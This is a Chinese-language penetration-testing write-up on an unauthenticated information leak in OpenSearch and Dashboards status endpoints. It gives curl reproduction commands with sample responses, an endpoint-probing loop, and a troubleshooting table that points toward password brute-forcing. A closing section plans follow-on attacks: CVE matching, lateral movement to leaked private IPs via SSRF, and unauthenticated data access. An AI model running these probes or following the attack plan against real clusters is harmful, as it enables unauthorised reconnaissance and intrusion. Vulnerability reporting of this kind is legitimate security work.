# AWS OpenSearch / OpenSearch Dashboards 状态端点未鉴权信息泄露

## 1. 结论（一句话）
OpenSearch Security 插件只对 ES 数据面（`/_cluster`、`/_cat`、`/_search`、`/_nodes`）与 Dashboards
业务面强制鉴权，但把 **两个状态端点排除在鉴权之外**，匿名即可读取版本、内部节点私网 IP、
启用插件清单与安全模式：

| 端点 | 匿名结果 | 泄露内容 |
|---|---|---|
| `GET /_dashboards/api/status` | 200，约 13KB JSON | Dashboards 版本、OpenSearch 节点版本、内部 VPC 节点 IP、全部启用插件、集群整体状态 |
| `GET /_plugins/_security/health` | 200 `{"message":null,"mode":"strict","status":"UP"}` | 鉴权模式（strict/permissive）、插件健康态 |
| `GET /_opendistro/_security/health` | 同上（兼容路径） | 同上 |

本身**不提供数据读写能力**，价值在于精确踩点：版本 → CVE 定位；私网 IP → 横向目标；
`mode` → 判断是否需要绕过鉴权。

## 2. 前置条件
- HTTP(S) 可达目标，无需任何凭据、Cookie、Token、内部 DNS（公网记录即可）。
- 目标可以是 AWS OpenSearch Service（CNAME 形如 `search-<name>-<id>.<region>.es.amazonaws.com`），
  也可以是自建 OpenSearch / OpenSearch Dashboards。
- 本机若配了系统代理，可走代理，也可 `--noproxy '*'` 直连；关键是同一出口做对照，避免代理页污染判定。

## 3. 复现步骤

### ① 主判据：Dashboards 状态
```bash
curl -sk -i 'https://<HOST>/_dashboards/api/status' | head -c 400
```
成立回显：
```http
HTTP/2 200
content-type: application/json; charset=utf-8
osd-name: osd

{"version":{"number":"3.5.0","build_hash":"ci-build","build_number":0,"build_snapshot":false},
 "status":{"overall":{"state":"green",...},
   "statuses":[{"id":"core:opensearch@3.5.0","message":"Ignoring version incompatibility between
     OpenSearch Dashboards v3.5.0 and the following OpenSearch nodes: v2.19.0 @ undefined (10.212.29.51)"},...]}}
```
从 `status.statuses[]` 里可直接抠出：
- Dashboards 精确版本（`version.number`）
- OpenSearch 节点版本（消息文本中的 `v2.19.0`）
- 内部节点私网 IP（消息文本括号中的 `10.212.29.51`）
- 全部启用插件（`statuses[].id` 形如 `core:opensearch@x.y.z`、`core:opensearchDashboards@x.y.z`）

### ② 安全插件健康态
```bash
curl -sk 'https://<HOST>/_plugins/_security/health'
curl -sk 'https://<HOST>/_opendistro/_security/health'   # 兼容路径，同回显
```
```json
{"message":null,"mode":"strict","status":"UP"}
```

### ③ 阳性对照（必做，证明是"端点被排除"而非整站裸奔）
```bash
curl -sk -o /dev/null -w '%{http_code}\n' 'https://<HOST>/'
# 401，响应头 www-authenticate: Basic realm="OpenSearch Security"
curl -sk -o /dev/null -w '%{http_code}\n' 'https://<HOST>/_cluster/health'
curl -sk -o /dev/null -w '%{http_code}\n' 'https://<HOST>/_cat/indices'
curl -sk -o /dev/null -w '%{http_code}\n' 'https://<HOST>/_plugins/_security/api/internalusers'
# 以上均应为 401
curl -sk -i 'https://<HOST>/_dashboards' | head -20
# 常见 302 → /_dashboards/auth/saml/captureUrlFragment?nextUrl=%2F_dashboards
# 说明 Dashboards 仅启用 SAML，无内部账号登录页，业务面匿名不可入
```

### ④ 顺手扩大战果（只做存在性判断，非本漏洞判据）
```bash
for p in /_dashboards/api/v1/status /_plugins/_security/authinfo /_nodes/http /_dashboards/api/saved_objects/_find; do
  printf '%-45s ' "$p"; curl -sk -o /dev/null -w '%{http_code}\n' "https://<HOST>$p"
done
```
除状态端点外通常全部 401；若出现 200，单独记录。

## 4. 判据
- `/_dashboards/api/status` 返回 **200 + JSON 含 `version.number`** → 成立。
- 同时 `/_plugins/_security/health` 返回 200 + `mode` → 双重佐证。
- 数据面 401 → 佐证泄露仅限被排除的状态端点。

## 5. 失败原因排查
| 现象 | 原因 | 处理 |
|---|---|---|
| 连 `/_dashboards/api/status` 也 401 | security plugin 未排除该路径，或前置 nginx/ALB 统一 Basic | 本条不适用，转常规口令爆破/绕鉴权 |
| 302 到登录页 | 请求被 Dashboards 前端路由接管 | 用完整路径 `/_dashboards/api/status`，不要漏 `_dashboards` |
| 404 / `no handler found` | 目标其实是纯 Elasticsearch 集群，不是 OpenSearch | 改试 `GET /`（ES 根 banner 含 `version.number` + `cluster_name`）、`/_cluster/health` |
| 502 / 返回 HTML 网关页 | 系统代理拦截或出口不通 | `curl --noproxy '*'` 或 `--resolve <HOST>:443:<IP>` 钉 IP 复测 |
| 403（AWS 侧） | OpenSearch 域启用了 VPC/IP 访问策略 | 需从内网侧或已确认的 SSRF 出口访问，公网不可达 |

## 6. 后续利用方向
1. 版本匹配已知 CVE（Dashboards/OpenSearch 各版本差异较大，先确认 `version.number` 再查）。
2. 私网 IP 作为内网横向候选，配合内网可达点（SSRF、跳板）打 `9200` / `5601`。
3. `mode=permissive` 时数据面可能无需认证，直接复测 `/_cat/indices`、`/_search`。
4. `mode=strict` 且仅 SAML 登录时，内部账号口令爆破意义不大，应转向插件/版本 CVE 或凭据泄露。
